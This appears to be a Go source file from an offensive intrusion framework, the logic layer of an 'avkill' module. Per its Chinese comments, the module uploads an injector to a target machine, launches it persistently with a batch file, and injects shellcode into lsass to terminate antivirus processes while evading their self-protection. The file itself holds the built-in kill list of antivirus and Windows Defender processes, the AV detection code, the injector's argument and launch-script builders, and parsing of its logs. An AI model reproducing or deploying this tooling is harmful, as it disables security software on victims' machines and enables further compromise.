// Package avkill 是「借 lsass 之手强杀杀软进程」的业务层（对等 AVKiller 思路，Windows x64）。
//
// 内置注入器用 Go 1.20 构建（PE 子系统 6.01），兼容 Windows 7 / Server 2008 R2
// 及更高版本；重新构建请用 scripts/build-avkill-legacy.sh，不要用主仓库的
// 新工具链（Go 1.21+ 会写成子系统 10.0，旧系统无法加载）。
//
// 目标端流程：把内置的 avkill.exe 上传到可写目录 → 用批处理 start /b 常驻拉起
// → avkill.exe 循环发现杀软进程，并把「终止该 PID」的 Shellcode 注入 lsass，
// 由 lsass 内的线程执行 OpenProcess/TerminateProcess（规避杀软自保护对普通
// 进程的拦截）→ 日志写文件，服务端轮询读取。
//
// 本包只做纯逻辑（白名单、任务清单、批处理、日志解析），不碰网络；
// 上传/执行由 API 层复用现有 fileops/engine 能力。
package avkill

import (
	"bytes"
	"encoding/csv"
	"errors"
	"fmt"
	"path/filepath"
	"regexp"
	"sort"
	"strconv"
	"strings"

	"aspartame/internal/engine/systool"

	"golang.org/x/text/encoding/simplifiedchinese"
)

const (
	// ToolName 是上传到目标端的注入器文件名。
	ToolName = "avkill.exe"
	// ReadyMarker 是注入器就绪日志标记（avkill.exe 首行输出）。
	ReadyMarker = "AVKILL READY"
	// ErrorMarker 是注入器致命错误日志标记。
	ErrorMarker = "AVKILL ERROR"
	// FilePrefix 是模块生成的所有远端文件前缀（清理时只删这个前缀）。
	FilePrefix = "avk_"
	// 目标进程数量上限（避免命令行过长/误操作）。
	MaxNames = 64
)

var (
	nameRe  = regexp.MustCompile(`^[A-Za-z0-9._$-]+$`)
	readyRe = regexp.MustCompile(`AVKILL READY pid=(\d+)`)
)

// critical 与服务端校验共用：这些进程被终止会直接影响系统稳定性。
var critical = map[string]bool{
	"system": true, "smss.exe": true, "csrss.exe": true, "wininit.exe": true,
	"services.exe": true, "winlogon.exe": true, "lsass.exe": true, "svchost.exe": true,
	"fontdrvhost.exe": true, "dwm.exe": true, "spoolsv.exe": true,
}

// curated 是目标上没有识别到杀软进程时的默认清单（国内主流 + 常见国际产品）。
var curated = []string{
	"360sd.exe", "360rp.exe", "360rps.exe", "360tray.exe", "360safe.exe",
	"ZhuDongFangYu.exe", "QHActiveDefense.exe", "360skylarsvc.exe", "LiveUpdate360.exe",
	"MsMpEng.exe", "NisSrv.exe", "MpDefenderCoreService.exe", "SecurityHealthService.exe",
	"HipsTray.exe", "HipsDaemon.exe", "wsctrl.exe",
	"QQPCRTP.exe", "QQPCTray.exe", "QMDL.exe", "QQPCMgr.exe",
	"kxetray.exe", "kxescore.exe", "kxemain.exe",
	"avp.exe", "egui.exe", "ekrn.exe", "AvastSvc.exe", "AvastUI.exe",
	"avgwdsvc.exe", "AVGUI.exe", "vsserv.exe", "bdagent.exe", "ccSvcHst.exe",
	"mcshield.exe", "mbamservice.exe",
}

// CuratedNames 返回默认杀软进程清单。
func CuratedNames() []string { return append([]string(nil), curated...) }

// Catalog 返回内置杀软特征库的「进程名(小写) → 杀软名」映射。
// 按杀软名排序构建，保证同一进程被多个产品登记时归属稳定。
func Catalog() map[string]string {
	names := make([]string, 0, len(systool.Signatures))
	for av := range systool.Signatures {
		names = append(names, av)
	}
	sort.Strings(names)
	out := make(map[string]string, 256)
	for _, av := range names {
		for _, p := range systool.Signatures[av].Processes {
			name := strings.ToLower(strings.TrimSpace(p))
			if name == "" {
				continue
			}
			if _, ok := out[name]; !ok {
				out[name] = av
			}
		}
	}
	return out
}

// NormalizeNames 解析操作者输入（逗号/分号/空白分隔，可带路径），
// 返回去重后的 exe 名；拒绝关键系统进程。
func NormalizeNames(raw string) ([]string, error) {
	fields := strings.FieldsFunc(raw, func(r rune) bool {
		switch r {
		case ',', ';', '|', '\r', '\n', '\t':
			return true
		}
		return false
	})
	seen := map[string]bool{}
	out := make([]string, 0, len(fields))
	for _, f := range fields {
		name := strings.Trim(strings.TrimSpace(f), `"'`)
		if name == "" {
			continue
		}
		if i := strings.LastIndexAny(name, `\/`); i >= 0 {
			name = name[i+1:]
		}
		if !strings.Contains(name, ".") {
			name += ".exe"
		}
		if !nameRe.MatchString(name) {
			return nil, fmt.Errorf("进程名不合法: %s", name)
		}
		lower := strings.ToLower(name)
		if critical[lower] {
			return nil, fmt.Errorf("不允许以关键系统进程为目标: %s", name)
		}
		if seen[lower] {
			continue
		}
		seen[lower] = true
		out = append(out, name)
		if len(out) > MaxNames {
			return nil, fmt.Errorf("目标进程过多（上限 %d）", MaxNames)
		}
	}
	return out, nil
}

// Proc 是 tasklist 输出的一条进程。
type Proc struct {
	Name string
	PID  uint32
}

// ParseTasklist 解析 `tasklist /FO CSV /NH` 输出（字段顺序：映像名称, PID, ...）。
// 非 CSV 行（提示信息/空行）会被忽略。
func ParseTasklist(out string) []Proc {
	reader := csv.NewReader(strings.NewReader(out))
	reader.FieldsPerRecord = -1
	reader.LazyQuotes = true
	var procs []Proc
	for {
		rec, err := reader.Read()
		if err != nil {
			break
		}
		if len(rec) < 2 {
			continue
		}
		name := strings.TrimSpace(rec[0])
		pid, err := strconv.ParseUint(strings.TrimSpace(rec[1]), 10, 32)
		if err != nil || name == "" || pid == 0 {
			continue
		}
		procs = append(procs, Proc{Name: name, PID: uint32(pid)})
	}
	return procs
}

// RunningAV 是目标上正在运行的一组杀软进程。
type RunningAV struct {
	Name      string   `json:"name"`
	Processes []string `json:"processes"`
	PIDs      []uint32 `json:"pids"`
}

// MatchRunning 用内置特征库标记正在运行的杀软，按杀软名排序。
func MatchRunning(procs []Proc) []RunningAV {
	catalog := Catalog()
	groups := map[string]*RunningAV{}
	for _, p := range procs {
		av, ok := catalog[strings.ToLower(p.Name)]
		if !ok {
			continue
		}
		g, ok := groups[av]
		if !ok {
			g = &RunningAV{Name: av}
			groups[av] = g
		}
		g.Processes = append(g.Processes, p.Name)
		g.PIDs = append(g.PIDs, p.PID)
	}
	out := make([]RunningAV, 0, len(groups))
	for _, g := range groups {
		sort.Strings(g.Processes)
		sort.Slice(g.PIDs, func(i, j int) bool { return g.PIDs[i] < g.PIDs[j] })
		out = append(out, *g)
	}
	sort.Slice(out, func(i, j int) bool { return strings.ToLower(out[i].Name) < strings.ToLower(out[j].Name) })
	return out
}

// NamesFromRunning 提取进程名（小写），用于注入器 -names 参数。
func NamesFromRunning(running []RunningAV) []string {
	seen := map[string]bool{}
	var out []string
	for _, g := range running {
		for _, p := range g.Processes {
			lower := strings.ToLower(p)
			if seen[lower] {
				continue
			}
			seen[lower] = true
			out = append(out, lower)
		}
	}
	sort.Strings(out)
	return out
}

// BuildArgs 生成 avkill.exe 的命令行参数。
func BuildArgs(names []string, intervalMS int, mode string, once bool) ([]string, error) {
	if len(names) == 0 {
		return nil, errors.New("至少需要一个目标进程名")
	}
	if len(names) > MaxNames {
		return nil, fmt.Errorf("目标进程过多（上限 %d）", MaxNames)
	}
	if intervalMS <= 0 {
		intervalMS = 500
	}
	if intervalMS < 100 || intervalMS > 60000 {
		return nil, errors.New("轮询间隔需在 100-60000 毫秒之间")
	}
	mode = strings.ToLower(strings.TrimSpace(mode))
	switch mode {
	case "":
		mode = "hijack"
	case "hijack", "thread":
	default:
		return nil, fmt.Errorf("未知注入方式: %s（可选 hijack/thread）", mode)
	}
	args := []string{
		"-names", strings.Join(names, ","),
		"-interval", strconv.Itoa(intervalMS),
		"-mode", mode,
	}
	if once {
		args = append(args, "-once")
	}
	return args, nil
}

// BuildStartBatch 生成「start /b 常驻拉起注入器并把输出写日志」的批处理。
// 非 ASCII 路径时切换 936 代码页并按 GBK 编码，避免中文目录乱码。
func BuildStartBatch(exePath, logPath string, args []string) []byte {
	parts := make([]string, 0, len(args)+1)
	parts = append(parts, Quote(exePath))
	for _, a := range args {
		parts = append(parts, Quote(a))
	}
	line := `start "" /b cmd /c "` + strings.Join(parts, " ") + ` > ` + Quote(logPath) + ` 2>&1"`
	lines := []string{"@echo off", line}
	script := strings.Join(lines, "\n")
	out := []byte(script)
	if !isASCII(script) {
		lines = append([]string{lines[0], "chcp 936>nul"}, lines[1:]...)
		script = strings.Join(lines, "\n")
		if enc, err := simplifiedchinese.GBK.NewEncoder().Bytes([]byte(script)); err == nil {
			out = enc
		}
	}
	return bytes.ReplaceAll(out, []byte("\n"), []byte("\r\n"))
}

// Quote 按 Windows CommandLineToArgvW 规则给参数加引号。
func Quote(s string) string {
	if s == "" {
		return `""`
	}
	if !strings.ContainsAny(s, " \t\"") {
		return s
	}
	var b strings.Builder
	b.WriteByte('"')
	backslashes := 0
	for _, r := range s {
		switch r {
		case '\\':
			backslashes++
		case '"':
			b.WriteString(strings.Repeat(`\`, backslashes+1))
			b.WriteByte('"')
			backslashes = 0
		default:
			if backslashes > 0 {
				b.WriteString(strings.Repeat(`\`, backslashes))
				backslashes = 0
			}
			b.WriteRune(r)
		}
	}
	if backslashes > 0 {
		b.WriteString(strings.Repeat(`\`, backslashes))
	}
	b.WriteByte('"')
	return b.String()
}

// ParseReady 从日志里取注入器 PID。
func ParseReady(logText string) (uint32, bool) {
	m := readyRe.FindStringSubmatch(logText)
	if len(m) != 2 {
		return 0, false
	}
	pid, err := strconv.ParseUint(m[1], 10, 32)
	if err != nil || pid == 0 {
		return 0, false
	}
	return uint32(pid), true
}

// LogError 返回最后一条致命错误日志（没有则为空）。
func LogError(logText string) string {
	last := ""
	for _, line := range strings.Split(strings.ReplaceAll(logText, "\r", ""), "\n") {
		if strings.Contains(line, ErrorMarker) {
			last = strings.TrimSpace(line)
		}
	}
	return last
}

// HasKill 判断日志里是否出现过成功终止记录。
func HasKill(logText string) bool { return strings.Contains(logText, "AVKILL KILL ") }

// Tail 截断过长的日志（保留尾部）。
func Tail(text string, max int) string {
	if max <= 0 || len(text) <= max {
		return text
	}
	cut := len(text) - max
	for cut < len(text) && cut > 0 && (text[cut]&0xC0) == 0x80 {
		cut++
	}
	return "…(earlier output truncated)\n" + text[cut:]
}

// CleanupAllowed 限制清理路径：只删本模块生成的文件（avk_ 前缀 + 固定扩展名），
// 防止 API 被当作任意文件删除器。
func CleanupAllowed(path string) bool {
	base := strings.ToLower(filepath.Base(strings.ReplaceAll(strings.TrimSpace(path), `\`, "/")))
	if !strings.HasPrefix(base, FilePrefix) {
		return false
	}
	switch {
	case strings.HasSuffix(base, ".exe"), strings.HasSuffix(base, ".bat"), strings.HasSuffix(base, ".log"):
		return true
	}
	return false
}

func isASCII(s string) bool {
	for i := 0; i < len(s); i++ {
		if s[i] >= 0x80 {
			return false
		}
	}
	return true
}
